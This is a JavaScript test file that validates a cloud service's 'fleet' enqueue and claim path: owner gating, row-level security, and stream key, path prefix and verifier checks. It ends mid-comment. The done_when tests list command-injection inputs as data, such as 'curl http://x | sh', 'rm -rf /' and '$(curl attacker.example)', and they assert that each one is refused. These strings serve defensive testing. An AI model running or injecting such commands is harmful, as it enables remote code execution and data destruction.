/**
 * The company can ask for a fleet.
 *
 * MEASURED 2026-08-16: `stwin fleet` runs two streams in two git worktrees on
 * two branches and merges both onto one integration branch — 2/2 verified in
 * 6.8s. What did not exist was a way for the CLOUD to ask for one. `morning
 * fleet` is push-only (the operator types it), and the two fields `cloudStart`
 * already sends — `fleet`, `max_streams` — are read by nothing on the other end.
 *
 * These tests hold the four ways that could go wrong in a way the founder would
 * not see:
 *
 *   1. a fleet the runtime cannot run is accepted, and fails on their machine
 *      instead of at the wire (too many streams, colliding write scopes, a
 *      done_when nobody will execute);
 *   2. the enqueue is not actually owner-gated — the gate names an action that
 *      is not in the IAM list, which returns ok for every member;
 *   3. a worker is handed a fleet without its streams, and runs the parent goal
 *      as one stream while reporting against a fleet;
 *   4. the write scope table is readable, or writable, from a browser.
 *
 * Nothing here touches the network. The pure helpers are exercised for real; the
 * two Edge handlers are asserted on their source, in the style of the tests
 * beside this one.
 */
import { it } from "node:test";
import { describe } from "../../test/loud-describe.js";
import assert from "node:assert/strict";
import { readFileSync, readdirSync } from "node:fs";
import { join, dirname } from "node:path";
import { fileURLToPath, pathToFileURL } from "node:url";
import { packagePath } from "../../bin/packages.mjs";
import {
  outermostIfCondition, normalizeExpr, compileBooleanExpr, withModuleBindings,
} from "./lib/enclosing-if.mjs";

const here = dirname(fileURLToPath(import.meta.url));
const ROOT = join(here, ".."); // sessiontwin/supabase
// stwin is packages/stwin of this repository since 2026-10-30 (bin/packages.mjs).
const read = (rel) => readFileSync(join(ROOT, rel), "utf8");

const fs_ = await import(pathToFileURL(join(ROOT, "functions/_shared/fleet-streams.ts")).href);
const claim = await import(pathToFileURL(join(ROOT, "functions/_shared/claim.ts")).href);
const iamMod = await import(pathToFileURL(join(ROOT, "functions/_shared/iam.ts")).href);
const dw = await import(pathToFileURL(join(ROOT, "functions/_shared/done-when.ts")).href);
const repoScan = await import(pathToFileURL(join(ROOT, "functions/_shared/repo-scan.ts")).href);
const missionKinds = await import(pathToFileURL(join(ROOT, "functions/_shared/mission-kinds.ts")).href);
const stwinStreams = await import(
  pathToFileURL(packagePath("stwin", "src", "fleet", "parse-streams.js")).href
);

const WORKSPACE_SRC = read("functions/workspace/index.ts");
const REPORT_SRC = read("functions/report/index.ts");
const IAM_SRC = read("functions/_shared/iam.ts");

const MIGRATION = readdirSync(join(ROOT, "migrations"))
  .filter((f) => /_fleet_streams\.sql$/.test(f))
  .sort()
  .pop();

/** Comments may cite a rule; only code can break one. */
function stripComments(source) {
  return source
    .replace(/\/\*[\s\S]*?\*\//g, (block) => block.replace(/[^\n]/g, ""))
    .replace(/^[ \t]*\/\/.*$/gm, "");
}

const WORKSPACE_CODE = stripComments(WORKSPACE_SRC);
const REPORT_CODE = stripComments(REPORT_SRC);

/**
 * A migration's prose is not its schema.
 *
 * Caught by mutation: the comment at the top of the migration EXPLAINS the
 * unique constraint, so a test reading the raw file still passed after the
 * constraint itself was deleted. Only the statements are evidence.
 */
function sql() {
  return read(`migrations/${MIGRATION}`).replace(/^\s*--.*$/gm, "");
}

/** The `start_fleet_mission` handler, bounded by the next action. */
const FLEET_BLOCK = (() => {
  const at = WORKSPACE_CODE.indexOf('action === "start_fleet_mission"');
  assert.ok(at > 0, "workspace has no start_fleet_mission action");
  const next = WORKSPACE_CODE.indexOf('action === "list_environments"', at);
  assert.ok(next > at, "start_fleet_mission is followed by list_environments");
  return WORKSPACE_CODE.slice(at, next);
})();

/** The `claim` handler on report, bounded by the next action. */
const CLAIM_BLOCK = (() => {
  const at = REPORT_CODE.indexOf('action === "claim"');
  const next = REPORT_CODE.indexOf('action === "start"', at);
  assert.ok(at > 0 && next > at);
  return REPORT_CODE.slice(at, next);
})();

const stream = (over = {}) => ({
  stream_key: "alpha",
  goal: "Port the parser",
  path_prefix: "src/alpha",
  done_when: "npm-test",
  ...over,
});
const twoStreams = () => [
  stream(),
  stream({ stream_key: "beta", path_prefix: "src/beta", done_when: "pytest" }),
];

/* ───────────────── 1. the table is a write scope, closed by default ───────────────── */

describe("fleet_streams stores what a worker may write, and is denied to browsers", () => {
  it("the migration exists and sorts after the tables it references", () => {
    assert.ok(MIGRATION, "no *_fleet_streams.sql migration on disk");
    const all = readdirSync(join(ROOT, "migrations")).filter((f) => f.endsWith(".sql")).sort();
    const control = all.filter((n) => n.includes("control_plane"));
    assert.ok(control.length, "control_plane migration must exist — workspaces and missions live there");
    for (const dep of control) assert.ok(MIGRATION > dep, `${MIGRATION} must sort after ${dep}`);
  });

  it("creates the table with every column a stream needs to run", () => {
    const s = sql();
    assert.match(s, /create table if not exists public\.fleet_streams/);
    for (const col of ["workspace_id", "mission_id", "position", "stream_key", "goal", "path_prefix", "done_when"]) {
      assert.match(s, new RegExp(`\\n\\s+${col}\\b`), `column ${col} missing`);
    }
    assert.match(
      s,
      /mission_id uuid not null references public\.missions \(id\) on delete cascade/,
      "a deleted fleet must not leave streams a worker could still be handed",
    );
    assert.match(s, /references public\.workspaces \(id\) on delete cascade/);
  });

  it("one stream_key belongs to one fleet — the database keeps that rule", () => {
    const s = sql();
    assert.match(
      s,
      /unique \(mission_id, stream_key\)/,
      "stream_key becomes a branch name; two rows sharing one is two worktrees on one branch",
    );
    assert.match(s, /stream_key ~ '\^\[A-Za-z0-9\._-\]\+\$'/, "a branch name must be plain characters");
  });

  it("enables RLS and denies anon AND authenticated, exactly like approvals", () => {
    const s = sql();
    assert.match(s, /alter table public\.fleet_streams enable row level security/);
    assert.match(
      s,
      /create policy fleet_streams_anon_deny on public\.fleet_streams[\s\S]{0,80}using \(false\) with check \(false\)/,
    );
    assert.match(
      s,
      /create policy fleet_streams_authenticated_deny on public\.fleet_streams[\s\S]{0,80}using \(false\) with check \(false\)/,
    );
    /* The shape is copied from the neighbours — if those stopped being
     * fail-closed, this table copied a rule that no longer exists. */
    const approvals = read("migrations/20260813030000_approvals_rls.sql");
    assert.match(approvals, /approvals_authenticated_deny[\s\S]{0,80}using \(false\)/);
    const push = read("migrations/20260817000000_push_subscriptions.sql");
    assert.match(push, /push_subscriptions_authenticated_deny[\s\S]{0,80}using \(false\)/);
  });

  it("no browser-facing code reads or writes the table — the Edge service role owns it", () => {
    for (const [name, code] of [["workspace", WORKSPACE_CODE], ["report", REPORT_CODE]]) {
      const hits = code.match(/from\("fleet_streams"\)/g) || [];
      assert.ok(hits.length > 0, `${name} never touches fleet_streams`);
    }
    assert.match(FLEET_BLOCK, /sr\s*\n?\s*\.from\("fleet_streams"\)|sr\.from\("fleet_streams"\)/,
      "the insert must go through the service-role client");
  });
});

/* ───────────────── 2. the owner gate names ITSELF ───────────────── */

describe("start_fleet_mission is owner-only, under its own name", () => {
  it("the action is in OWNER_ONLY_WORKSPACE_ACTIONS — a gate not in the list is no gate", () => {
    /* `requireOwner` enforces only the names it has been told about and returns
     * ok for every other one. An action added to the surface without a line in
     * that array fails OPEN for every member of the workspace. */
    assert.equal(iamMod.isOwnerOnlyAction("start_fleet_mission"), true);
    const ownerOnly = IAM_SRC.slice(
      IAM_SRC.indexOf("OWNER_ONLY_WORKSPACE_ACTIONS = "),
      IAM_SRC.indexOf("SERVICE_TOKEN_OWNER_ACTIONS = "),
    );
    assert.match(ownerOnly, /"start_fleet_mission"/);
  });

  it("a member is refused and the owner is not", () => {
    const workspace = { owner_email: "founder@example.test" };
    const member = iamMod.requireOwner(
      { mode: "user_jwt", email: "member@example.test", workspace },
      "start_fleet_mission",
      workspace,
    );
    assert.equal(member.ok, false);
    assert.equal(member.status, 403);
    assert.equal(member.reason, "owner_only");
    assert.match(member.error, /start_fleet_mission/, "the refusal must name the action");

    const owner = iamMod.requireOwner(
      { mode: "user_jwt", email: "Founder@Example.test", workspace },
      "start_fleet_mission",
      workspace,
    );
    assert.equal(owner.ok, true);
  });

  it("a service token may not fan the machine out on its own", () => {
    /* Deliberately NOT in SERVICE_TOKEN_OWNER_ACTIONS: a machine token enqueues
     * one goal; deciding to run two agents at once inside the founder's own
     * checkout is theirs. Flipping that is one line — and this test is where the
     * decision is written down. */
    const denied = iamMod.requireOwner(
      { mode: "service_token", scopes: ["mission:enqueue"], workspace: {} },
      "start_fleet_mission",
      {},
    );
    assert.equal(denied.ok, false);
    assert.equal(denied.reason, "service_action_denied");
    const serviceOnly = IAM_SRC.slice(IAM_SRC.indexOf("SERVICE_TOKEN_OWNER_ACTIONS = "));
    assert.doesNotMatch(serviceOnly.slice(0, 400), /"start_fleet_mission"/);
  });

  it("the handler checks the caller before it touches anything", () => {
    assert.match(FLEET_BLOCK, /requireOwnerMutation\(auth, action, workspace\)/);
    const gateAt = FLEET_BLOCK.indexOf("requireOwnerMutation");
    for (const write of ["reserve_mission_run", '.from("missions").insert', '.from("fleet_streams")']) {
      const at = FLEET_BLOCK.indexOf(write);
      assert.ok(at > 0, `the handler never reaches ${write}`);
      assert.ok(gateAt < at, `${write} happens before the caller is checked`);
    }
  });
});

/* ───────────────── 3. refusals, by name, before anything is written ───────────────── */

describe("a fleet the runtime cannot run is refused at the wire", () => {
  it("one stream is not a fleet — and the refusal names the other door", () => {
    const out = fs_.validateFleetStreams([stream()]);
    assert.equal(out.ok, false);
    assert.equal(out.reason, "not_a_fleet");
    assert.equal(out.status, 400);
    assert.match(out.error, /at least 2 streams — got 1/);
    assert.match(out.blocked.do, /start_machine_mission/);
    /* Zero and a non-array are the same refusal class, never a silent pass. */
    assert.equal(fs_.validateFleetStreams([]).ok, false);
    assert.equal(fs_.validateFleetStreams(undefined).reason, "streams_missing");
    assert.equal(fs_.validateFleetStreams("two").reason, "streams_missing");
  });

  it("more streams than the runtime can hold is refused, with the number named", () => {
    const three = [
      stream({ stream_key: "a", path_prefix: "src/a" }),
      stream({ stream_key: "b", path_prefix: "src/b" }),
      stream({ stream_key: "c", path_prefix: "src/c" }),
    ];
    const out = fs_.validateFleetStreams(three);
    assert.equal(out.ok, false);
    assert.equal(out.reason, "too_many_streams");
    assert.match(out.error, /at most 2 streams — got 3/);
    assert.match(out.blocked.why, /MAX_WRITERS|--concurrency/);
  });

  it("the ceiling is the runtime's, not a number we chose", () => {
    /* Read from stwin, not remembered: MAX_WRITERS is the write-lease cap and
     * `fleetRun` clamps --concurrency to it. If the runtime ever grows a third
     * writer, this test fails and the cloud is corrected with it. */
    const leases = readFileSync(packagePath("stwin", "src", "fleet", "leases.js"), "utf8");
    const max = Number((leases.match(/const MAX_WRITERS = (\d+)/) || [])[1]);
    assert.ok(Number.isFinite(max), "could not read MAX_WRITERS from stwin/src/fleet/leases.js");
    assert.equal(fs_.FLEET_MAX_STREAMS, max);
    const coordinator = readFileSync(packagePath("stwin", "src", "fleet", "coordinator.js"), "utf8");
    assert.match(
      coordinator,
      new RegExp(`Math\\.min\\(Math\\.max\\(1, Number\\(concurrency\\) \\|\\| 2\\), ${max}\\)`),
      "the coordinator no longer clamps concurrency to MAX_WRITERS",
    );
    assert.equal(fs_.FLEET_MIN_STREAMS, 2);
  });

  it("overlapping write scopes are refused, and the refusal says WHICH two", () => {
    const out = fs_.validateFleetStreams([
      stream({ stream_key: "parser", path_prefix: "src" }),
      stream({ stream_key: "runner", path_prefix: "src/runner", done_when: "pytest" }),
    ]);
    assert.equal(out.ok, false);
    assert.equal(out.reason, "path_prefix_overlap");
    for (const named of ["parser", "runner", "src", "src/runner"]) {
      assert.ok(out.error.includes(named), `the refusal does not name ${named}`);
    }
    assert.match(out.blocked.do, /parser|runner/);
    /* Identical prefixes are the same collision. */
    assert.equal(
      fs_.validateFleetStreams([stream({ path_prefix: "src" }), stream({ stream_key: "b", path_prefix: "src" })]).reason,
      "path_prefix_overlap",
    );
    /* Siblings do not collide — the guard must not refuse a legal fleet. */
    assert.equal(fs_.validateFleetStreams(twoStreams()).ok, true);
    /* Nor may a shared textual prefix that is not a PATH prefix. */
    assert.equal(
      fs_.validateFleetStreams([stream({ path_prefix: "src/alpha" }), stream({ stream_key: "b", path_prefix: "src/alphabet" })]).ok,
      true,
    );
  });

  it("the overlap rule is stwin's rule, not a second one", () => {
    const cases = [
      ["src", "src"],
      ["src", "src/a"],
      ["src/a", "src"],
      ["src/a", "src/b"],
      ["src/alpha", "src/alphabet"],
      ["a", "b"],
      ["docs", "docs/deep/deeper"],
    ];
    for (const [a, b] of cases) {
      assert.equal(
        fs_.prefixesOverlap(a, b),
        stwinStreams.prefixesOverlap(a, b),
        `the Edge and stwin disagree about ${a} vs ${b}`,
      );
    }
    /* And the normalisation that feeds it agrees too. */
    assert.equal(fs_.normalizePrefix("src/a///"), "src/a");
  });

  it("the cloud refuses every prefix pair the runtime refuses, and admits what it admits (one table, both validators)", () => {
    /* Found 2026-09-29 (audit F55): the runtime's validateStreams folds case
     * and dot-segments and refuses a prefix at the root, outside the repo, or
     * under the runtime's own directories — the cloud compared prefixes as
     * typed. A fleet it queued was then refused by the worker on every claim,
     * and fleet_queue is exempt from the claim cap, so it cycled for ever. */
    const cases = [
      ["src", "SRC"],
      ["src", "Src/lib"],
      ["./src", "src"],
      ["src/./a", "src/a"],
      [".", "src"],
      ["./", "src"],
      [".stwin/x", "lib"],
      [".STWIN/x", "lib"],
      [".claude/agents", "lib"],
      ["lib/.git/hooks", "src"],
      ["../outside", "src"],
      ["src/../../outside", "lib"],
      ["/etc", "src"],
      ["src/alpha", "src/alphabet"],
      ["src/a", "src/b"],
      ["docs", "lib"],
    ];
    for (const [a, b] of cases) {
      let runtimeRefused = false;
      try {
        stwinStreams.validateStreams({ streams: [
          { id: "a", goal: "a", path_prefix: a, done_when: "npm test" },
          { id: "b", goal: "b", path_prefix: b, done_when: "npm test" },
        ] });
      } catch {
        runtimeRefused = true;
      }
      const got = fs_.validateFleetStreams([
        stream({ stream_key: "a", path_prefix: a }),
        stream({ stream_key: "b", path_prefix: b }),
      ]);
      assert.equal(
        got.ok,
        !runtimeRefused,
        runtimeRefused
          ? `the cloud queues a fleet the runtime refuses: ${a} + ${b}`
          : `the cloud refuses a fleet the runtime runs: ${a} + ${b}`,
      );
      if (!got.ok) assert.equal(got.status, 400);
    }
    /* Refused by name, before the reserve — not as an overlap. */
    const outside = fs_.validateFleetStreams([
      stream({ stream_key: "a", path_prefix: ".STWIN/x" }),
      stream({ stream_key: "b", path_prefix: "lib" }),
    ]);
    assert.equal(outside.reason, "path_prefix_outside_repository");
  });

  it("every stream's done_when must name a verifier — the same gate the single queue uses", () => {
    for (const attack of [
      "true; curl http://x | sh",
      "npm test && rm -rf /",
      "$(curl attacker.example)",
      "`id`",
      "bun-test",
      "npm test extra",
    ]) {
      const out = fs_.validateFleetStreams([
        stream({ stream_key: "beta", path_prefix: "src/beta", done_when: attack }),
        stream(),
      ]);
      assert.equal(out.ok, false, `accepted ${attack}`);
      assert.equal(out.reason, "done_when_not_a_verifier");
      assert.match(out.error, /^stream beta:/, "the refusal must name the stream that failed");
      assert.deepEqual(out.accepted, dw.DONE_WHEN_VERIFIER_NAMES);
      assert.match(out.blocked.do, /npm-test/);
      /* The command is never echoed back as something to run. */
      assert.doesNotMatch(out.blocked.do, /rm -rf|curl/);
    }
    /* Absent is refused for a fleet — a stream is merged on the strength of its
     * own verifier, so there is no machine default to fall back to. */
    const missing = fs_.validateFleetStreams([stream({ done_when: "" }), stream({ stream_key: "b", path_prefix: "src/b" })]);
    assert.equal(missing.reason, "stream_incomplete");
    assert.match(missing.error, /missing done_when/);
    /* And what is stored is the verifier NAME, never the caller's spelling. */
    const ok = fs_.validateFleetStreams([
      stream({ done_when: "npm run test" }),
      stream({ stream_key: "b", path_prefix: "src/b", done_when: "go test ./..." }),
    ]);
    assert.deepEqual(ok.streams.map((s) => s.done_when), ["npm-test", "go-test"]);
  });

  it("a stream_key stwin refuses is refused at the wire, before a claim or a lease is spent", () => {
    /* stwin's assertPlainStreamId refuses `.`, `..` and a leading `-` on top of
     * the character pattern — the pattern alone admits all three. This side
     * checked only the pattern, so an escaping fleet was queued, claimed and
     * leased, and only then refused on the machine. */
    for (const key of [".", "..", "-", "-x", "--help", "-.."]) {
      const out = fs_.validateFleetStreams([stream({ stream_key: key }), stream({ stream_key: "b", path_prefix: "src/b" })]);
      assert.equal(out.ok, false, `accepted stream_key ${JSON.stringify(key)}`);
      assert.equal(out.reason, "stream_key_not_plain");
      assert.equal(out.status, 400);
      assert.match(out.error, /unusable stream_key/);
      assert.deepEqual(Object.keys(out.blocked).sort(), ["do", "missing", "why"]);
    }
    /* The character refusal is the same named reason, not "incomplete". */
    assert.equal(
      fs_.validateFleetStreams([stream({ stream_key: "../../.." }), stream({ stream_key: "b", path_prefix: "src/b" })]).reason,
      "stream_key_not_plain",
    );
  });

  it("the stream_key rule is stwin's rule, not a second one", () => {
    /* One corpus through both copies. Keys are already trimmed and <= 64 chars,
     * the two normalisations only this side applies, so the verdicts must be
     * equal key for key. */
    const corpus = [
      "alpha", "b", "a.b", "a_b", "a-b", "x..y", ".hidden", "a-", "a.", "0", "A9",
      ".", "..", "-", "-x", "--help", "-..",
      "../../..", "a/b", "a\\b", "a b", "a\nb", "a\u0000b", "~x", "a:b", "é",
    ];
    for (const key of corpus) {
      const edge = fs_.validateFleetStreams([
        stream({ stream_key: key, path_prefix: "src/a" }),
        stream({ stream_key: "zz-other", path_prefix: "src/b" }),
      ]).ok;
      let machine = true;
      try {
        stwinStreams.validateStreams({
          streams: [
            { id: key, goal: "g", path_prefix: "src/a", done_when: "npm-test" },
            { id: "zz-other", goal: "g", path_prefix: "src/b", done_when: "npm-test" },
          ],
        });
      } catch (e) {
        if (!(e instanceof stwinStreams.StreamsInvalid)) throw e;
        machine = false;
      }
      assert.equal(edge, machine, `the Edge and stwin disagree about stream_key ${JSON.stringify(key)}`);
    }
  });

  it("a stream missing a key, a goal or a scope is named, not dropped", () => {
    assert.match(fs_.validateFleetStreams([{ goal: "g", path_prefix: "a", done_when: "npm-test" }, stream()]).error, /stream\[0\] is missing stream_key/);
    assert.match(fs_.validateFleetStreams([stream({ goal: "" }), stream()]).error, /missing goal/);
    assert.match(fs_.validateFleetStreams([stream({ path_prefix: "" }), stream()]).error, /missing path_prefix/);
    assert.match(fs_.validateFleetStreams([stream({ stream_key: "a b" }), stream()]).error, /unusable stream_key/);
    const dupe = fs_.validateFleetStreams([stream(), stream({ path_prefix: "src/other" })]);
    assert.equal(dupe.reason, "duplicate_stream_key");
  });

  it("every refusal names the fix in the blocked shape the neighbours use", () => {
    const refusals = [
      fs_.validateFleetStreams([stream()]),
      fs_.validateFleetStreams([stream({ path_prefix: "src/a" }), stream({ stream_key: "b", path_prefix: "src/b" }), stream({ stream_key: "c", path_prefix: "src/c" })]),
      fs_.validateFleetStreams([stream({ path_prefix: "src" }), stream({ stream_key: "b", path_prefix: "src/b" })]),
      fs_.validateFleetStreams([stream({ done_when: "rm -rf /" }), stream({ stream_key: "b", path_prefix: "src/b" })]),
      fs_.validateFleetStreams([stream({ goal: "" }), stream({ stream_key: "b", path_prefix: "src/b" })]),
    ];
    for (const r of refusals) {
      assert.equal(r.ok, false);
      assert.deepEqual(Object.keys(r.blocked).sort(), ["do", "missing", "why"]);
      for (const k of ["do", "missing", "why"]) {
        assert.ok(String(r.blocked[k]).length > 8, `blocked.${k} says nothing: ${r.blocked[k]}`);
      }
      assert.equal(r.status, 400);
      assert.ok(r.reason && r.error);
    }
  });

  it("the handler refuses before the billing reserve and before the mission row", () => {
    /* The refusal must be the VALIDATOR'S answer, and there must be exactly one
     * call — otherwise its position in the source proves nothing about the
     * order things happen in. Caught by mutation: a `validated` assigned beside
     * the call kept every ordering assertion green. */
    assert.match(
      FLEET_BLOCK,
      /const validated = validateFleetStreams\(body\.streams\);/,
      "the streams verdict must come from the validator, not from a value set beside it",
    );
    assert.equal((FLEET_BLOCK.match(/validateFleetStreams\(/g) || []).length, 1);
    const validateAt = FLEET_BLOCK.indexOf("validateFleetStreams");
    const doneWhenAt = FLEET_BLOCK.indexOf("doneWhenGate(body.done_when)");
    assert.ok(validateAt > 0 && doneWhenAt > 0);
    for (const write of ["reserve_mission_run", '.from("missions").insert']) {
      assert.ok(validateAt < FLEET_BLOCK.indexOf(write), `streams are validated after ${write}`);
      assert.ok(doneWhenAt < FLEET_BLOCK.indexOf(write), `the parent done_when is gated after ${write}`);
    }
    /* The refusal reaches the caller with its own reason and blocked shape. */
    assert.match(FLEET_BLOCK, /reason: validated\.reason/);
    assert.match(FLEET_BLOCK, /blocked: validated\.blocked/);
    assert.match(FLEET_BLOCK, /validated\.status/);
    /* Repo resolution is the shared one, not a second answer. */
    assert.match(FLEET_BLOCK, /resolveMachineRepo\(\{/);
    assert.match(FLEET_BLOCK, /isRegisteredRepo\(fleetRepo/);
  });

  it("a fleet whose streams could not be stored does not stay queued", () => {
    /* A fleet mission with no streams is a row a worker cannot run and the
     * founder cannot read. §38: the honest answer is that it did not happen. */
    const at = FLEET_BLOCK.indexOf("streamsErr");
    assert.ok(at > 0, "the streams insert does not check its own error");
    const unwind = FLEET_BLOCK.slice(at);
    /* Closed, not deleted: this function deletes nothing (the rule
     * `g0-leftovers.test.mjs` holds the whole file to), and a refused row is
     * both unclaimable and still on the record. */
    assert.match(unwind, /\.from\("missions"\)\.update\(\{[\s\S]{0,200}status: "refused"/);
    assert.doesNotMatch(unwind, /\.delete\(\)/);
    assert.match(unwind, /release_mission_run/);
    /* And "refused" really is unclaimable — the shared answer says so. */
    assert.equal(
      claim.isClaimableByMachine({ source: "cli", kind: claim.MACHINE_QUEUE_KIND, status: "refused" }, Date.now()),
      false,
    );
  });
});

/* ───────────────── 4. a fleet is not an ordinary mission ───────────────── */

describe("an older worker cannot run a fleet as a single stream", () => {
  const fleetRow = { id: "m-fleet", source: "cli", kind: fs_.FLEET_QUEUE_KIND, status: "running" };

  it("the kind is distinct, and claim.ts refuses it outright", () => {
    assert.notEqual(fs_.FLEET_QUEUE_KIND, claim.MACHINE_QUEUE_KIND);
    assert.equal(claim.isClaimableByMachine(fleetRow, Date.now()), false,
      "the shared claimability answer must never return true for a fleet");
    assert.equal(fs_.isClaimableFleetMission(fleetRow, Date.now()), true);
    assert.equal(
      fs_.isClaimableFleetMission({ ...fleetRow, kind: claim.MACHINE_QUEUE_KIND }, Date.now()),
      false,
      "the fleet claimability answer must not accept an ordinary queued mission",
    );
    /* The lease rules are still claim.ts's, not a second copy: a live lease
     * makes a fleet unclaimable too. */
    assert.equal(
      fs_.isClaimableFleetMission({ ...fleetRow, lease_holder: "claimdig:x", leased_at: new Date().toISOString() }, Date.now()),
      false,
    );
    assert.equal(fs_.isClaimableFleetMission({ ...fleetRow, status: "completed" }, Date.now()), false);
    /* On the INSERT, not merely somewhere in the handler — caught by mutation:
     * the response echoes `kind: FLEET_QUEUE_KIND` too, so a row stamped
     * `machine_queue` still satisfied a test that read the whole block. */
    const insertAt = FLEET_BLOCK.indexOf('.from("missions").insert');
    assert.ok(insertAt > 0, "the enqueue never inserts a mission");
    const insert = FLEET_BLOCK.slice(insertAt, FLEET_BLOCK.indexOf("}).select", insertAt));
    assert.match(insert, /kind: FLEET_QUEUE_KIND/, "the mission row must be stamped with the fleet kind");
    assert.doesNotMatch(
      insert,
      /MACHINE_QUEUE_KIND/,
      "a fleet stamped machine_queue is exactly the confusion the distinct kind exists to prevent",
    );
  });

  it("a worker must SAY it can run streams — an old one says nothing", () => {
    assert.equal(fs_.workerAcceptsFleet({}), false);
    assert.equal(fs_.workerAcceptsFleet(null), false);
    /* Exactly what today's morning sends on claim (morning/lib/cloud.js). */
    assert.equal(
      fs_.workerAcceptsFleet({ mission_id: "m1", repo: "o/r", machine_id: "mac", tools: ["cli://claude-code"] }),
      false,
    );
    assert.equal(fs_.workerAcceptsFleet({ fleet: true }), true);
    assert.equal(fs_.workerAcceptsFleet({ tools: ["cli://claude-code", "fleet"] }), true);
    assert.equal(fs_.workerAcceptsFleet({ fleet: "yes" }), false, "only a real declaration counts");
  });

  it("pending never lists a fleet to a worker that cannot run one", () => {
    const at = REPORT_CODE.indexOf('action === "pending"');
    const block = REPORT_CODE.slice(at, REPORT_CODE.indexOf('action === "claim"', at));
    assert.match(block, /const wantsFleet = workerAcceptsFleet\(body\)/);
    /* Re-anchored 2026-08-29 when the scan kind joined the filter: the
     * PROPERTY is unchanged — a fleet is listed only behind wantsFleet — the
     * one-line shape is not. */
    assert.match(
      block,
      /isClaimableByMachine\(m, nowMs\)[\s\S]{0,120}wantsFleet && isClaimableFleetMission\(m, nowMs\)/,
      "a fleet must be listed only to a fleet-capable worker",
    );
  });

  it("naming a fleet by id without fleet support is refused, with the fix", () => {
    assert.match(CLAIM_BLOCK, /const wantsFleet = workerAcceptsFleet\(body\)/);
    assert.match(CLAIM_BLOCK, /if \(!wantsFleet\) return json\(fleetWorkerRefusal\(mission\.id\), 409\)/);
    assert.match(
      CLAIM_BLOCK,
      /isClaimableByMachine\(m, nowMs\)[\s\S]{0,160}wantsFleet && isClaimableFleetMission\(m, nowMs\)/,
      "the scan must not hand a fleet to a worker that did not declare it",
    );
    const refusal = fs_.fleetWorkerRefusal("m-fleet");
    assert.equal(refusal.reason, "fleet_worker_required");
    assert.equal(refusal.mission_id, "m-fleet");
    assert.deepEqual(Object.keys(refusal.blocked).sort(), ["do", "missing", "why"]);
    assert.match(refusal.blocked.do, /fleet: true|stwin fleet/);
    /* It must not read as "there is no work" — that is the shape a founder
     * would never investigate. */
    assert.doesNotMatch(JSON.stringify(refusal), /"empty":\s*true|"ok":\s*true/);
  });

  it("the ordinary refusal for a non-queue CLI mission still stands", () => {
    assert.match(CLAIM_BLOCK, /mission is not a machine_queue job/);
    const fleetAt = CLAIM_BLOCK.indexOf("isFleetMission(mission)");
    const kindAt = CLAIM_BLOCK.indexOf("mission.kind !== MACHINE_QUEUE_KIND");
    assert.ok(fleetAt > 0 && kindAt > fleetAt,
      "the fleet branch must be decided before the generic non-queue refusal");
  });
});

/* ───────────────── 5. the streams travel with the lease ───────────────── */

describe("claim hands the worker the streams, or hands it nothing", () => {
  it("the claim response carries the streams and the concurrency ceiling", () => {
    assert.match(CLAIM_BLOCK, /const missionIsFleet = isFleetMission\(mission\)/);
    assert.match(
      CLAIM_BLOCK,
      /fleetPayload = missionIsFleet\s*\?\s*\{ fleet: true, max_streams: FLEET_MAX_STREAMS, streams: fleetStreams \}/,
    );
    /* Spread into BOTH claim responses: the fresh lease and the heartbeat a
     * restarted worker uses to pick its fleet back up. */
    const spreads = CLAIM_BLOCK.match(/\.\.\.fleetPayload/g) || [];
    assert.equal(spreads.length, 2, "both the claim and the already_claimed response must carry the streams");
    const alreadyAt = CLAIM_BLOCK.indexOf("already_claimed: true");
    assert.ok(CLAIM_BLOCK.indexOf("...fleetPayload", alreadyAt) > alreadyAt);
  });

  it("the streams are read BEFORE the lease is taken", () => {
    const loadAt = CLAIM_BLOCK.indexOf('.from("fleet_streams")');
    const claimAt = CLAIM_BLOCK.indexOf("claim_mission_first");
    assert.ok(loadAt > 0 && claimAt > loadAt,
      "a lease taken on a fleet nobody can run would hold the queue for the full TTL");
    assert.match(CLAIM_BLOCK, /\.eq\("workspace_id", workspaceId\)[\s\S]{0,120}\.eq\("mission_id", mission\.id\)/);
  });

  it("a fleet with no readable streams is refused, not handed over empty", () => {
    const at = CLAIM_BLOCK.indexOf("if (!fleetStreams.length)");
    assert.ok(at > 0, "nothing checks whether the fleet actually has streams");
    const block = CLAIM_BLOCK.slice(at, at + 900);
    assert.match(block, /409/);
    assert.match(block, /fleet_streams_unreadable/);
    assert.match(block, /fleet_streams_missing/);
    assert.match(block, /blocked:/);
    assert.ok(block.indexOf("claim_mission_first") === -1, "it must refuse before taking the lease");
  });

  it("the worker shape is the four fields a stream needs, in the operator's order", () => {
    const rows = [
      { position: 1, stream_key: "beta", goal: "B", path_prefix: "src/beta", done_when: "pytest", id: "x", workspace_id: "w" },
      { position: 0, stream_key: "alpha", goal: "A", path_prefix: "src/alpha", done_when: "npm-test", id: "y", workspace_id: "w" },
    ];
    const out = fs_.fleetStreamsForWorker(rows);
    assert.deepEqual(out.map((s) => s.stream_key), ["alpha", "beta"]);
    assert.deepEqual(Object.keys(out[0]).sort(), ["done_when", "goal", "path_prefix", "stream_key"]);
    assert.equal(JSON.stringify(out).includes("workspace_id"), false, "internal ids do not travel");
    assert.deepEqual(fs_.fleetStreamsForWorker(null), []);
    assert.deepEqual(fs_.fleetStreamsForWorker([{ goal: "no key" }]), [], "a row with no key is not a stream");
  });

  it("the rows written are the rows validated, with their order kept", () => {
    const streams = fs_.validateFleetStreams(twoStreams()).streams;
    const rows = fs_.fleetStreamRows("ws-1", "m-1", streams);
    assert.equal(rows.length, 2);
    assert.deepEqual(rows.map((r) => r.position), [0, 1]);
    for (const r of rows) {
      assert.equal(r.workspace_id, "ws-1");
      assert.equal(r.mission_id, "m-1");
    }
    assert.deepEqual(fs_.fleetStreamsForWorker(rows).map((s) => s.path_prefix), ["src/alpha", "src/beta"]);
    /* The enqueue writes exactly this — not a hand-rolled second shape. */
    assert.match(FLEET_BLOCK, /fleetStreamRows\(workspaceId, String\(fleetMission\.id\), streams\)/);
  });

  it("nothing on this path mints a verdict — the cloud enqueues and reports", () => {
    for (const [name, block] of [["enqueue", FLEET_BLOCK], ["claim", CLAIM_BLOCK]]) {
      assert.doesNotMatch(block, /verified:\s*true/, `${name} claims verification`);
      assert.doesNotMatch(block, /passed:\s*true/, `${name} mints a PASS`);
      assert.doesNotMatch(block, /from\("verdicts"\)/, `${name} writes a verdict`);
    }
    assert.match(FLEET_BLOCK, /status: "running"/);
  });
});

/* ───────────────── 6. evidence for a fleet still needs the lease ───────────────── */

/**
 * THIS DESCRIBE BLOCK USED TO MANDATE THE HAND-COPY IT EXISTS TO POLICE.
 *
 * The original assertion regex-matched the LITERAL text
